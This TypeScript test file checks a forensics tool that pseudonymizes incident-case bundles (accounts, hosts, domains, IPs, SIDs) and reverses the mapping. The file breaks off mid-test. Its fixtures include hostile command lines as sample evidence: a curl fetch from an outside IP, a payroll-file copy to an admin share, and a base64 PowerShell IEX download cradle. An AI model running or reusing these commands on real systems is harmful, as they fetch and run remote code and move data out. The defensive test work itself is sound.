import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { defaultSettings, getDb, RemnDB, setDb, type Case } from '../../db/schema'
import { restoreCaseBundle, writeCaseBundle } from '../caseBundle'
import { anonymizeCaseBundle, reidentify, type AnonymizeBundleOptions } from './bundle'
import { Anonymizer } from './engine'
import { editDistance, orgNames, punycodeToUnicode, resembles, skeleton } from './lookalike'
import { compressV6, expandV6, Pseudonymizer } from './pseudonyms'
import { pseudonymShaped, Reidentifier, StreamReidentifier } from './reverse'

vi.mock('../../state/store', () => ({ toast: vi.fn(), useStore: { getState: () => ({ setCurrentCase: vi.fn(), bumpRules: vi.fn() }) } }))

let db: RemnDB
let kase: Case
const SID = 'S-1-5-21-1004336348-1177238915-682003330'
const RAW = `<Event><System><Computer>WS-0042.acme.local</Computer></System><EventData><Data Name="TargetUserName">jdupont</Data><Data Name="TargetDomainName">ACME</Data><Data Name="TargetUserSid">${SID}-1107</Data><Data Name="IpAddress">10.20.30.41</Data><Data Name="WorkstationName">LAPTOP-FIN7</Data></EventData></Event>`

beforeEach(async () => {
  db = new RemnDB(`anon-${Math.random()}`)
  setDb(db)
  kase = {
    id: 1,
    name: 'ACME ransomware',
    analyst: 'Claire Martin',
    createdAt: 1,
    updatedAt: 1,
    storage: 'browser',
    settings: { ...defaultSettings(), internalDomains: ['acme-corp.fr'], vipNames: ['Pierre Lefebvre'], internalIps: ['10.20.30.0/24'] },
  }
  await db.cases.add(kase)
  await db.evidence.add({ id: 9, caseId: 1, name: 'WS-0042-Security.evtx', kind: 'evtx', status: 'done', count: 3 } as never)
  await db.evidence.add({ id: 10, caseId: 1, name: 'inbox.mbox', kind: 'mail', status: 'done', count: 1 } as never)
  await db.events.bulkAdd([
    {
      id: 80,
      caseId: 1,
      evidenceId: 9,
      ts: 1,
      eventId: 4624,
      computer: 'WS-0042.acme.local',
      targetUser: 'jdupont',
      targetDomain: 'ACME',
      ipAddress: '10.20.30.41',
      workstation: 'LAPTOP-FIN7',
      logonType: 3,
      raw: RAW,
      data: { TargetUserName: 'jdupont', TargetUserSid: `${SID}-1107`, TargetDomainName: 'ACME', IpAddress: '10.20.30.41' },
    },
    {
      id: 81,
      caseId: 1,
      evidenceId: 9,
      ts: 2,
      eventId: 4688,
      computer: 'WS-0042.acme.local',
      subjectUser: 'jdupont',
      commandLine: 'net use \\\\FILESRV01\\finance /user:ACME\\jdupont & copy C:\\Users\\jdupont\\Documents\\paie.xlsx \\\\10.20.30.7\\c$ & curl http://185.220.101.4/x',
      processName: 'C:\\Windows\\System32\\cmd.exe',
      data: { SubjectUserSid: `${SID}-500`, SubjectUserName: 'Administrator', SubjectLogonId: '0x3e7' },
    },
    {
      id: 82,
      caseId: 1,
      evidenceId: 9,
      ts: 3,
      eventId: 0,
      recordKind: 'event',
      artifactType: 'ual',
      targetUser: 'jean.dupont@acme-corp.fr',
      ipAddress: '2a01:cb00:1234:5600::1',
      data: { UserId: 'jean.dupont@acme-corp.fr', OrganizationId: '6f1e3a2b-0c4d-4e5f-8a9b-0c1d2e3f4a5b', ClientIP: '185.220.101.4', UserAgent: 'Mozilla/5.0' },
    },
  ] as never)
  await db.mails.add({
    id: 70,
    caseId: 1,
    evidenceId: 10,
    subject: 'Facture ACME - Pierre Lefebvre',
    fromName: 'Comptabilité',
    fromAddr: 'billing@evil-invoices.com',
    fromDomain: 'evil-invoices.com',
    risk: 80,
    to: [{ name: 'Jean Dupont', addr: 'jean.dupont@acme-corp.fr', domain: 'acme-corp.fr' }],
    cc: [],
    bcc: [],
    originIp: '185.220.101.4',
    messageId: '<abc123@mail.acme-corp.fr>',
  } as never)
  await db.mailBodies.put({
    mailId: 70,
    caseId: 1,
    bodyText: 'Bonjour Jean, merci de régler. Voir https://acme-corp-secure.com/pay',
    bodyHtml: '<p>Bonjour Jean</p>',
    headersText: 'Received: from mx.acme-corp.fr (10.20.30.9)',
    visibleText: null,
  })
  await db.findings.add({
    id: 90,
    caseId: 1,
    key: 'win-admin-share-access|81',
    ruleId: 'win-admin-share-access',
    title: 'Admin share accessed by jdupont on WS-0042',
    source: 'events',
    refs: [81],
    entities: { user: 'jdupont', host: 'WS-0042', ip: '10.20.30.7' },
    status: 'new',
  } as never)
  await db.caseNotes.add({ id: 10, caseId: 1, text: 'jdupont (Jean Dupont) logged on to WS-0042 from 10.20.30.41; SID ' + SID + '-1107', link: { source: 'events', id: 80 } } as never)
  await db.kv.bulkPut([
    { key: 'chains-1', value: { chains: [{ id: 'chain-jean.dupont@acme-corp.fr-70', identity: 'jean.dupont@acme-corp.fr', seed: { id: 70 }, steps: [{ source: 'events', id: 82, refs: [82] }] }] } },
    { key: 'chain-reviews-1', value: { 'chain-jean.dupont@acme-corp.fr-70': { verdict: 'malicious', narrative: 'Jean Dupont clicked; token reused from 185.220.101.4' } } },
  ])
})
afterEach(async () => {
  await db.delete()
  setDb(null)
})

async function bundle(): Promise<File> {
  const chunks: string[] = []
  await writeCaseBundle(kase, { write: async (t) => void chunks.push(t) })
  return new File(chunks, 'case.remn.ndjson')
}

async function anonymize(options: AnonymizeBundleOptions = {}) {
  const chunks: string[] = []
  const result = await anonymizeCaseBundle(await bundle(), { write: async (t) => void chunks.push(t) }, options)
  return { text: chunks.join(''), file: new File(chunks, 'anon.remn.ndjson'), ...result }
}

const SECRETS = [
  'jdupont',
  'jean.dupont',
  'Jean Dupont',
  'Dupont',
  'acme',
  'ACME',
  'WS-0042',
  'LAPTOP-FIN7',
  'FILESRV01',
  '10.20.30.41',
  '10.20.30.7',
  '1004336348',
  '6f1e3a2b-0c4d',
  'Pierre Lefebvre',
  'Claire Martin',
]

describe('anonymized case bundle', () => {
  it('leaves none of the organisation names anywhere in the package', async () => {
    const { text } = await anonymize({ terms: ['paie'] })
    for (const s of SECRETS) expect(text.toLowerCase().includes(s.toLowerCase()), s).toBe(false)
    expect(text).not.toContain('paie.xlsx')
    // what the investigation needs stays
    for (const s of ['win-admin-share-access', 'C:\\\\Windows\\\\System32\\\\cmd.exe', 'Administrator', 'evil-invoices.com', '185.220.101.4', '0x3e7', 'Mozilla/5.0']) expect(text, s).toContain(s)
  })

  it('maps each name the same way in every field, raw XML, free text and keys', async () => {
    const { text } = await anonymize()
    const rows = text
      .trim()
      .split('\n')
      .map((l) => JSON.parse(l))
    const events = rows.filter((r) => r.table === 'events').map((r) => r.row)
    const e80 = events.find((e) => e.id === 80)
    const user = e80.targetUser as string
    // jdupont beside Jean Dupont: an initial, then the surname's token
    expect(user).toMatch(/^j--user-[0-9a-f]{6,}$/)
    expect(e80.data.TargetUserName).toBe(user)
    expect(e80.raw).toContain(`>${user}<`)
    const host = (e80.computer as string).split('.')[0]
    // what the name says of the machine's job stays: WS-0042 is a workstation still
    expect(host).toMatch(/^WS-[0-9A-F]{6,}$/)
    expect(e80.raw).toContain(`<Computer>${e80.computer}</Computer>`)
    // NetBIOS domain, DNS domain label and the client's domain label are one token
    expect(e80.targetDomain).toMatch(/^ORG-[0-9A-F]{6,}$/)
    expect((e80.computer as string).toLowerCase()).toContain(`.${e80.targetDomain.toLowerCase()}.local`)
    const finding = rows.find((r) => r.table === 'findings').row
    expect(finding.entities.user).toBe(user)
    expect(finding.entities.host).toBe(host)
    expect(finding.title).toContain(user)
    const note = rows.find((r) => r.table === 'caseNotes').row.text as string
    expect(note).toContain(user)
    expect(note).toContain(e80.ipAddress)
    // the command line's share host, profile path and account
    const cmd = events.find((e) => e.id === 81).commandLine as string
    expect(cmd).toContain(`C:\\Users\\${user}\\Documents`)
    expect(cmd).toContain(`/user:${e80.targetDomain}\\${user}`)
    expect(cmd).not.toContain('FILESRV01')
    // the chain id and the review keyed by it stay the same string
    const chains = rows.find((r) => r.table === 'kv' && r.row.key === 'chains-1').row.value.chains[0]
    const reviews = rows.find((r) => r.table === 'kv' && r.row.key === 'chain-reviews-1').row.value
    expect(Object.keys(reviews)).toEqual([chains.id])
    expect(chains.id).toBe(`chain-${chains.identity}-70`)
  })

  it('keeps subnets, private ranges, RIDs and the rule ids findings join on', async () => {
    const { text } = await anonymize()
    const rows = text
      .trim()
      .split('\n')
      .map((l) => JSON.parse(l))
    const events = rows.filter((r) => r.table === 'events').map((r) => r.row)
    const ip = events.find((e) => e.id === 80).ipAddress as string
    expect(ip).toMatch(/^10\.\d+\.\d+\.\d+$/)
    const share = /\\\\(10\.\d+\.\d+\.\d+)\\c\$/.exec(events.find((e) => e.id === 81).commandLine)![1]
    expect(share.split('.').slice(0, 3)).toEqual(ip.split('.').slice(0, 3))
    expect(events.find((e) => e.id === 80).data.TargetUserSid).toMatch(/^S-1-5-21-\d+-\d+-\d+-1107$/)
    expect(events.find((e) => e.id === 81).data.SubjectUserSid).toMatch(/^S-1-5-21-\d+-\d+-\d+-500$/)
    expect(events.find((e) => e.id === 81).data.SubjectUserSid.replace(/-500$/, '')).toBe(events.find((e) => e.id === 80).data.TargetUserSid.replace(/-1107$/, ''))
    const finding = rows.find((r) => r.table === 'findings').row
    expect(finding).toMatchObject({ key: 'win-admin-share-access|81', ruleId: 'win-admin-share-access' })
    const header = rows[0]
    expect(header.case.name).toMatch(/\(anonymized\)$/)
    expect(header.case.settings.internalIps).toEqual([`${ip.split('.').slice(0, 3).join('.')}.0/24`])
    expect(header.anonymized.keyId).toMatch(/^[0-9a-f]{12}$/)
  })

  it('imports as a case whose findings, notes and chain reviews still join', async () => {
    const { file } = await anonymize({ passphrase: 'correct horse battery staple' })
    const id = await restoreCaseBundle(file)
    const restored = await getDb().cases.get(id)
    expect(restored?.name).toContain('(anonymized)')
    const finding = (await getDb().findings.where('caseId').equals(id).toArray())[0]
    const event = (await getDb().events.where('caseId').equals(id).toArray()).find((e) => e.eventId === 4688)!
    expect(finding.refs).toEqual([event.id])
    const reviews = (await getDb().kv.get(`chain-reviews-${id}`))?.value as Record<string, unknown>
    const chains = (await getDb().kv.get(`chains-${id}`))?.value as { chains: { id: string }[] }
    expect(Object.keys(reviews)).toEqual([chains.chains[0].id])
  })

  it('gives the same pseudonyms for the same passphrase, and others for another', async () => {
    const a = await anonymize({ passphrase: 'one long passphrase' })
    const b = await anonymize({ passphrase: 'one long passphrase' })
    const c = await anonymize({ passphrase: 'another passphrase' })
    const user = (r: { map: { entries: { original: string; pseudonym: string }[] } }) => r.map.entries.find((e) => e.original === 'dupont')!.pseudonym
    expect(user(a)).toBe(user(b))
    expect(user(a)).not.toBe(user(c))
    expect(a.map.keyId).toBe(b.map.keyId)
    expect(a.map.keyId).not.toBe(c.map.keyId)
  }, 20_000)

  it('replaces internet addresses and external domains only when asked', async () => {
    const { text, map } = await anonymize({ external: true })
    expect(text).not.toContain('185.220.101.4')
    expect(text).not.toContain('evil-invoices')
    expect(text).toMatch(/198\.(18|19)\.\d+\.\d+/)
    expect(text).toContain('Mozilla/5.0')
    // the map reads a pseudonymized sentence back
    const rows = text
      .trim()
      .split('\n')
      .map((l) => JSON.parse(l))
    const note = rows.find((r) => r.table === 'caseNotes').row.text as string
    expect(reidentify(note, map)).toBe('jdupont (Jean Dupont) logged on to WS-0042 from 10.20.30.41; SID ' + SID + '-1107')
  })

  it('leaves out raw XML, mail HTML and headers when asked', async () => {
    const { text } = await anonymize({ dropRaw: true })
    expect(text).not.toContain('"raw"')
    expect(text).not.toContain('"bodyHtml"')
    expect(text).not.toContain('"headersText"')
    expect(text).toContain('"bodyText"')
  })

  it('refuses a bundle that is already anonymized or damaged', async () => {
    const { file } = await anonymize()
    await expect(anonymizeCaseBundle(file, { write: async () => undefined })).rejects.toThrow(/already anonymized/)
    const original = await (await bundle()).text()
    const damaged = new File([original.replace('jdupont', 'jdupond')], 'x.ndjson')
    await expect(anonymizeCaseBundle(damaged, { write: async () => undefined })).rejects.toThrow(/hash mismatch/)
  })
})

describe('pseudonyms', () => {
  it('permutes private IPv4 addresses inside their range, keeping subnets, and keeps special ones', async () => {
    const p = await Pseudonymizer.create(new Uint8Array(32).fill(7))
    const a = p.ipv4('192.168.10.20', false)
    const b = p.ipv4('192.168.10.21', false)
    expect(a.startsWith('192.168.')).toBe(true)
    expect(a.split('.')[2]).toBe(b.split('.')[2])
    expect(a).not.toBe(b)
    expect(p.ipv4('192.168.10.255', false).endsWith('.255')).toBe(true)
    for (const keep of ['127.0.0.1', '0.0.0.0', '255.255.255.255', '224.0.0.251', '8.8.8.8', '203.0.113.5']) expect(p.ipv4(keep, false)).toBe(keep)
    expect(p.ipv4('8.8.8.8', true)).toMatch(/^198\.1[89]\./)
    // a bijection: 254 hosts give 254 distinct addresses
    const seen = new Set<string>()
    for (let i = 1; i < 255; i++) seen.add(p.ipv4(`10.0.0.${i}`, false))
    expect(seen.size).toBe(254)
  })

  it('reads and writes IPv6 and keeps the scope of an internal one', async () => {
    expect(expandV6('fe80::1')).toEqual([0xfe80, 0, 0, 0, 0, 0, 0, 1])
    expect(expandV6('::ffff:10.1.2.3')).toEqual([0, 0, 0, 0, 0, 0xffff, 0x0a01, 0x0203])
    expect(expandV6('12:30:45')).toBeNull()
    expect(compressV6([0x2001, 0xdb8, 0, 0, 0, 0, 0, 1])).toBe('2001:db8::1')
    const p = await Pseudonymizer.create(new Uint8Array(32).fill(1))
    expect(p.ipv6('fe80::1c2b:3a4d:5e6f:7081', false)).toMatch(/^fe80:/)
    expect(p.ipv6('2a01:cb00::1', false)).toBe('2a01:cb00::1')
    expect(p.ipv6('2a01:cb00::1', true)).toMatch(/^2001:db8:/)
    expect(p.ipv6('::ffff:10.1.2.3', false)).toMatch(/^::ffff:10\./)
    expect(p.mac('00:1A:2B:3C:4D:5E')).toMatch(/^00:1A:2B:[0-9A-F]{2}:[0-9A-F]{2}:[0-9A-F]{2}$/)
    expect(p.guid('{6F1E3A2B-0C4D-4E5F-8A9B-0C1D2E3F4A5B}')).toMatch(/^\{[0-9A-F]{8}-[0-9A-F]{4}-4[0-9A-F]{3}-[89AB][0-9A-F]{3}-[0-9A-F]{12}\}$/)
  })
})

/** A case with two companies, people named three ways, and the domains that imitate it. */
async function learnt(options: ConstructorParameters<typeof Anonymizer>[1] = {}) {
  const p = await Pseudonymizer.create(new Uint8Array(32).fill(3))
  const a = new Anonymizer(p, { keepRuleIds: false, terms: ['Projet Atlas'], ...options })
  a.learn('case', {
    name: 'ACME exfiltration',
    settings: { internalDomains: ['acme-corp.fr', 'acmefr.onmicrosoft.com', 'beta-industries.com'], vipNames: ['Pierre Lefebvre'], internalIps: ['10.20.0.0/16', '203.5.113.0/24'] },
  })
  a.learn('events', { computer: 'PAR-DC01.corp.acme-corp.fr', targetUser: 'jdupont', targetDomain: 'ACME', workstation: 'LAPTOP-FIN7', subjectUser: 'adm_jdupont' })
  a.learn('events', { computer: 'FILESRV01', targetUser: 'svc-backup', userId: 'jean.dupont@acme-corp.fr', displayName: 'Jean Dupont' })
  a.learn('events', { targetUser: 'hmartin', userId: 'helene.martin@beta-industries.com', displayName: 'Hélène MARTIN' })
  a.learn('mails', { fromName: 'IT Support', fromAddr: 'it@acrne-corp.fr', fromDomain: 'acrne-corp.fr', to: [{ name: 'Dupont, Jean', addr: 'jean.dupont@acme-corp.fr' }] })
  a.learn('mails', { fromDomain: 'acme-corp-secure.com', urls: ['https://login.acme-c0rp.fr/x', 'https://аcme-corp.fr/', 'https://xn--cme-corp-06g.fr/'] })
  a.finish()
  const back = () => new Reidentifier(p.used.values(), p)
  return { p, a, back, both: (t: string) => [a.text(t), back().text(a.text(t))] }
}
const tail = (token: string) => /[0-9a-f]{6,}$/i.exec(token)![0].toLowerCase()

describe('what names share is kept', () => {
  it('gives one surname one tail in an account, a mailbox, a display name in any order, and an admin account', async () => {
    const { a } = await learnt()
    const out = a.text('ACME\\jdupont|jean.dupont@acme-corp.fr|Jean Dupont|DUPONT Jean|Dupont, Jean|adm_jdupont|JDUPONT|jdupont2')
    const [nb, mail, d1, d2, d3, adm, upper, numbered] = out.split('|')
    const surname = tail(nb)
    expect(nb).toMatch(/^ORG-[0-9A-F]{6}\\j--user-[0-9a-f]{6}$/)
    expect(mail).toMatch(new RegExp(`^user-[0-9a-f]{6}\\.user-${surname}@org-[0-9a-f]{6}-corp\\.fr$`))
    const given = /^user-([0-9a-f]{6})\./.exec(mail)![1]
    expect(d1).toBe(`Name-${given} Name-${surname}`)
    expect(d2).toBe(`NAME-${surname.toUpperCase()} Name-${given}`)
    expect(d3).toBe(`Name-${surname}, Name-${given}`)
    expect(adm).toBe(`adm_j--user-${surname}`)
    expect(upper).toBe(`J--USER-${surname.toUpperCase()}`)
    expect(numbered).toBe(`j--user-${surname}--2`)
    expect(out.toLowerCase()).not.toMatch(/dupont|jean|acme/)
  })

  it('reads an accented name and its plain spelling as one, and a private address elsewhere', async () => {
    const { a } = await learnt()
    const [upn, sam, shown, plain, own] = a.text('helene.martin@beta-industries.com|hmartin|Hélène MARTIN|Helene Martin|martin.helene@gmail.com').split('|')
    const [given, surname] = [/^user-([0-9a-f]+)\./.exec(upn)![1], /\.user-([0-9a-f]+)@/.exec(upn)![1]]
    expect(sam).toBe(`h--user-${surname}`)
    expect(shown).toBe(`Name-${given} NAME-${surname.toUpperCase()}`)
    expect(plain).toBe(`Name-${given} Name-${surname}`)
    // her own address at a mail provider: the provider stays, her name does not
    expect(own).toBe(`user-${surname}.user-${given}@gmail.com`)
  })

  it('finds the account a known person usually has, though no field holds it', async () => {
    const { a } = await learnt()
    const out = a.text('Pierre Lefebvre plefebvre p.lefebvre@acme-corp.fr pierre.lefebvre')
    const [given, surname] = [/^Name-([0-9a-f]+) /.exec(out)![1], /^Name-[0-9a-f]+ Name-([0-9a-f]+)/.exec(out)![1]]
    expect(out).toBe(`Name-${given} Name-${surname} p--user-${surname} p.user-${surname}@${a.text('acme-corp.fr')} user-${given}.user-${surname}`)
  })

  it('gives one company one token across its domains, tenant, NetBIOS name and compound names', async () => {
    const { a } = await learnt()
    const org = a.text('ACME').toLowerCase()
    expect(org).toMatch(/^org-[0-9a-f]{6}$/)
    const cases: [string, string][] = [
      ['acme-corp.fr', `${org}-corp.fr`],
      ['acmefr.onmicrosoft.com', `${org}--fr.onmicrosoft.com`],
      ['acme.sharepoint.com', `${org}.sharepoint.com`],
      ['acme-my.sharepoint.com', `${org}-my.sharepoint.com`],
      ['svc_acme', `svc_${org}`],
      ['AcmeVPN', `O${org.slice(1)}--VPN`],
      ['ACME_GPO_Workstations', `${org.toUpperCase()}_GPO_Workstations`],
      ['acmebackup', `${org}--backup`],
      ['acme2024', `${org}--2024`],
      ['acme-corp-secure.com', `${org}-corp-secure.com`],
      ['jdupont%40acme-corp.fr', `${a.text('jdupont')}%40${org}-corp.fr`],
    ]
    for (const [input, expected] of cases) expect(a.text(input), input).toBe(expected)
    expect(a.text('ws7.corp.acme-corp.fr')).toMatch(new RegExp(`^ws-[0-9a-f]{6}\\.corp\\.${org}-corp\\.fr$`))
    // another company of the case is another token; a sub-domain of it shows the same one
    const beta = a.text('BETA').toLowerCase()
    expect(beta).not.toBe(org)
    expect(a.text('vpn.beta-industries.com')).toMatch(new RegExp(`^vpn\\.${beta}-org-[0-9a-f]{6}\\.com$`))
    expect(a.text('BETA\\hmartin')).toBe(`${beta.toUpperCase()}\\${a.text('hmartin')}`)
  })

  it('takes a domain registered under the organisation name for a sister company, and its people for the organisation', async () => {
    const { a, p } = await learnt()
    const text = 'p.lefebvre@fr.acmegroup.com wrote from WS9.fr.acmegroup.com to bob.stone@acmeville.org'
    a.learnFreeText(text)
    a.finish()
    const org = a.text('ACME').toLowerCase()
    const out = a.text(text)
    expect(out).toContain(`@fr.${org}--group.com`)
    expect(out).toMatch(new RegExp(`WS-[0-9A-F]{6}\\.fr\\.${org}--group\\.com`))
    expect(out).not.toMatch(/lefebvre|ws9/i)
    // the same surname as the person the case settings name
    expect(tail(out.split('@')[0])).toBe(tail(a.text('Lefebvre')))
    // a word that only begins like the name is no sister company
    expect(out).toContain('bob.stone@acmeville.org')
    expect(new Reidentifier(p.used.values(), p).text(out)).toBe(text)
  })

  it('knows a client from the listed words alone: its domains, its name written joined, the accounts under it', async () => {
    const p = await Pseudonymizer.create(new Uint8Array(32).fill(5))
    const a = new Anonymizer(p, { keepRuleIds: false, terms: ['Nord Logistique', 'nordlog.eu'] })
    const text =
      'Chez Nord Logistique, NORDLOG\\mbernard (marc.bernard@nord-logistique.fr) a ouvert srv-file02.corp.nord-logistique.fr, ' +
      'puis a.petit@nordlogistique-group.com et it@nord-1ogistique.fr ont suivi. LOGISTIQUE\\zoe.roux aussi, plus tard sur paris.nordlog.eu.'
    a.learnFreeText(text)
    a.finish()
    const out = a.text(text)
    for (const secret of ['nord', 'logistique', 'bernard', 'petit', 'file02', 'roux']) expect(out.toLowerCase(), secret).not.toContain(secret)
    const phrase = a.text('Nord Logistique').toLowerCase()
    expect(phrase).toMatch(/^term-[0-9a-f]{6}$/)
    // the joined forms say whose forms they are, and each is its own
    const hyphen = new RegExp(`@(${phrase}-form-[0-9a-f]{2})\\.fr`).exec(out)![1]
    const joined = new RegExp(`@(${phrase}-form-[0-9a-f]{2})-group\\.com`).exec(out)![1]
    expect(hyphen).not.toBe(joined)
    expect(out).toContain(`.corp.${hyphen}.fr`)
    expect(out).toMatch(/it@org-[0-9a-f]{6}-org-[0-9a-f]{6}-lookalike-[0-9a-f]{2}\.fr/)
    // an account met under a name not yet known as the organisation's is learnt once the name is
    expect(tail(/\\(m--user-[0-9a-f]{6})/.exec(out)![1])).toBe(tail(/\((\S+?)@/.exec(out)![1]))
    expect(out).toMatch(/ORG-[0-9A-F]{6}\\user-[0-9a-f]{6}\.user-[0-9a-f]{6} aussi/)
    expect(new Reidentifier(p.used.values(), p).text(out)).toBe(text)
  })

  it('leaves a short name inside a common word, counts it, and replaces it when asked', async () => {
    const p = await Pseudonymizer.create(new Uint8Array(32).fill(5))
    const make = (options: ConstructorParameters<typeof Anonymizer>[1]) => {
      const a = new Anonymizer(p, options)
      a.learn('case', { settings: { internalDomains: ['total.fr'] } })
      a.finish()
      return a
    }
    const a = make({})
    expect(a.text('subtotal TotalBytes total.fr TOTAL\\x totalfr')).toMatch(/^subtotal Org-[0-9a-f]{6}--Bytes org-[0-9a-f]{6}\.fr ORG-[0-9A-F]{6}\\x org-[0-9a-f]{6}--fr$/)
    expect([...a.inside.keys()]).toEqual(['subtotal'])
    expect(a.leftovers('subtotal').inside).toEqual(['subtotal'])
    expect(make({ strictNames: true }).text('subtotal')).toMatch(/^sub--org-[0-9a-f]{6}$/)
    expect(make({ terms: ['total'] }).text('subtotal')).toMatch(/^sub--term-[0-9a-f]{6}$/)
  })

  it('says of a domain that imitates the organisation what it imitates, and no more', async () => {
    const { a, both } = await learnt()
    const org = a.text('acme').toLowerCase()
    for (const d of ['acrne-corp.fr', 'аcme-corp.fr', 'xn--cme-corp-06g.fr']) {
      const [out, back] = both(`it@${d}`)
      expect(out, d).toMatch(new RegExp(`^it@${org}-lookalike-[0-9a-f]{2}(-corp)?\\.fr$`))
      expect(back).toBe(`it@${d}`)
    }
    // three imitations are three names
    expect(new Set(['acrne', 'аcme'].map((l) => a.text(`${l}-corp.fr`))).size).toBe(2)
    // the organisation's name written in full in another domain is its token; a domain that is neither stays
    expect(a.text('https://login.acme-c0rp.fr/x evil.com acne.org')).toBe(`https://login.${org}-c0rp.fr/x evil.com acne.org`)
  })

  it('keeps what a computer name says of its job and hides the rest', async () => {
    const { a } = await learnt()
    expect(a.text('PAR-DC01 FILESRV01 LAPTOP-FIN7 LAPTOP-FIN7$ \\\\FILESRV01\\finance$')).toMatch(
      /^DC-([0-9A-F]{6}) FILE-SRV-([0-9A-F]{6}) LAPTOP-([0-9A-F]{6}) LAPTOP-\3\$ \\\\FILE-SRV-\2\\finance\$$/,
    )
  })

  it('replaces telephone numbers, IBANs and the organisation own internet range, and reads each back', async () => {
    const { both, a } = await learnt()
    const [out, back] = both('+33 1 23 45 67 89 / 01 23 45 67 89 / FR76 3000 6000 0112 3456 7890 189 / 203.5.113.7 / 8.8.8.8 / 2026-11-03 14:22:01 / 10.0.19041.1234')
    const parts = out.split(' / ')
    expect(parts[0]).toMatch(/^\+33 1 \d\d \d\d \d\d \d\d$/)
    expect(parts[0]).not.toBe('+33 1 23 45 67 89')
    expect(parts[1]).toBe(`01 ${parts[0].slice(6)}`)
    expect(parts[2]).toMatch(/^FR\d\d \d{4} \d{4} \d{4} \d{4} \d{4} \d{3}$/)
    expect(parts[2]).not.toContain('3000 6000')
    expect(parts[3]).toMatch(/^198\.1[89]\./)
    expect(parts.slice(4)).toEqual(['8.8.8.8', '2026-11-03 14:22:01', '10.0.19041.1234'])
    expect(back).toContain('+33 1 23 45 67 89 / 01 23 45 67 89 / FR76 3000 6000 0112 3456 7890 189 / 203.5.113.7')
    // letters and digits that are not an IBAN are not taken for one
    expect(a.text('WS01 FILE DATA 1234')).toBe('WS01 FILE DATA 1234')
  })

  it('rewrites text held in base64 and encodes it again', async () => {
    const { both } = await learnt()
    const utf16 = (t: string) => btoa(String.fromCharCode(...[...t].flatMap((c) => [c.charCodeAt(0) & 0xff, c.charCodeAt(0) >> 8])))
    const command = 'IEX (New-Object Net.WebClient).DownloadString("http://PAR-DC01.corp.acme-corp.fr/a.ps1") # jdupont'
    const [out, back] = both(`powershell -enc ${utf16(command)} ; echo ${btoa('curl -u jdupont:x https://acme-corp.fr/api')}`)
    const blobs = out.match(/[A-Za-z0-9+/]{24,}={0,2}/g)!
    const wide = new TextDecoder('utf-16le').decode(Uint8Array.from(atob(blobs[0]), (c) => c.charCodeAt(0)))
    expect(wide).toMatch(/^IEX \(New-Object Net\.WebClient\)\.DownloadString\("http:\/\/DC-[0-9A-F]{6}\.corp\.org-[0-9a-f]{6}-corp\.fr\/a\.ps1"\) # j--user-[0-9a-f]{6}$/)
    expect(atob(blobs[1])).toMatch(/^curl -u j--user-[0-9a-f]{6}:x https:\/\/org-[0-9a-f]{6}-corp\.fr\/api$/)
    expect(back).toBe(`powershell -enc ${utf16(command)} ; echo ${btoa('curl -u jdupont:x https://acme-corp.fr/api')}`)
    // a hash, a path and binary are left as they are
    const kept =
      'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 /usr/local/share/applications/defaults ' + btoa(String.fromCharCode(...Array.from({ length: 40 }, (_, i) => (i * 37) % 256)))
    expect(both(kept)[0]).toBe(kept)
  })
})

describe('reading pseudonyms back', () => {
  it('returns every text to what it was', async () => {
    const { both } = await learnt()
    for (const t of [
      'ACME\\jdupont logged on to PAR-DC01 from 10.20.30.41 (jean.dupont@acme-corp.fr, Jean Dupont; DUPONT Jean; Dupont, Jean)',
      'adm_jdupont jdupont2 JDUPONT svc-backup svc_acme AcmeVPN acmefr.onmicrosoft.com acme.sharepoint.com ACME_GPO_Workstations subtotal acmebackup',
      'mail from it@acrne-corp.fr https://login.acme-c0rp.fr/x https://аcme-corp.fr/ acme-corp-secure.com evil.com paris.acme-corp.fr ws7.corp.acme-corp.fr',
      'C:\\Users\\jdupont.ACME\\Desktop\\Projet Atlas\\notes.txt \\\\FILESRV01\\finance$ LAPTOP-FIN7$ CN=Jean Dupont,OU=Paris,DC=corp,DC=acme-corp,DC=fr',
      'S-1-5-21-1004336348-1177238915-682003330-1107 00:1A:2B:3C:4D:5E fe80::1c2b:3a4d:5e6f:7081 --acme-corp net use --user jdupont',
    ])
      expect(both(t)[1]).toBe(t)
  })

  it('reads back what a reader built from pseudonyms: a subnet, a SID with another RID, a new address of a known company', async () => {
    const { a, back } = await learnt()
    const ip = a.text('10.20.30.41')
    const sid = a.text('S-1-5-21-1004336348-1177238915-682003330-1107')
    const org = a.text('acme')
    a.text('jdupont')
    const r = back()
    expect(r.text(`${ip.split('.').slice(0, 3).join('.')}.0/24`)).toBe('10.20.30.0/24')
    expect(r.text(ip.replace(/\d+$/, (d) => String(Number(d) === 254 ? 1 : Number(d) + 1)))).toMatch(/^10\.20\.30\.\d+$/)
    expect(r.text(sid.replace(/-1107$/, '-500'))).toBe('S-1-5-21-1004336348-1177238915-682003330-500')
    expect(r.text(`nobody@${org}-corp.fr and ${org.toUpperCase()}\\x and regex ${org}-corp\\.fr`)).toBe('nobody@acme-corp.fr and ACME\\x and regex acme-corp\\.fr')
    expect(r.value({ filter: { user: a.text('jdupont'), [a.text('jdupont')]: [ip] } })).toEqual({ filter: { user: 'jdupont', jdupont: ['10.20.30.41'] } })
  })

  it('reads a text back as it arrives, whatever the pieces', async () => {
    const { a, back } = await learnt()
    const real = 'The account jdupont (Jean Dupont) on PAR-DC01 called +33 1 23 45 67 89 then acmefr.onmicrosoft.com.\nNext: 10.20.30.41 and it@acrne-corp.fr'
    const sent = a.text(real)
    for (const size of [1, 2, 3, 5, 7, 11, 64]) {
      const s = new StreamReidentifier(back())
      let out = ''
      for (let i = 0; i < sent.length; i += size) out += s.push(sent.slice(i, i + size))
      expect(out + s.flush(), `pieces of ${size}`).toBe(real)
    }
  })
})

describe('what a model writes back', () => {
  it('reads a pseudonym written with a typographic or an escaped hyphen, glue included', async () => {
    const { a, back } = await learnt()
    const token = a.text('jdupont')
    expect(token).toMatch(/^j--user-[0-9a-f]{6}$/)
    for (const hyphen of ['‐', '‑', '–', '−', '\\-']) expect(back().text(`(${token.replace(/-/g, hyphen)})`), hyphen).toBe('(jdupont)')
    // a dash that is punctuation stays one
    const host = a.text('PAR-DC01')
    expect(back().text(`${token} – then ${host}—done`)).toBe('jdupont – then PAR-DC01—done')
  })

  it('tells what is shaped as a pseudonym from what is not', () => {
    expect(pseudonymShaped('user-4be2c1, Org-3FA9C2-lookalike-7c and term-aa11bb-form-0d; host-12ab, user-guide, id-card, org-chart, name-4be2c1x')).toEqual([
      'user-4be2c1',
      'org-3fa9c2-lookalike-7c',
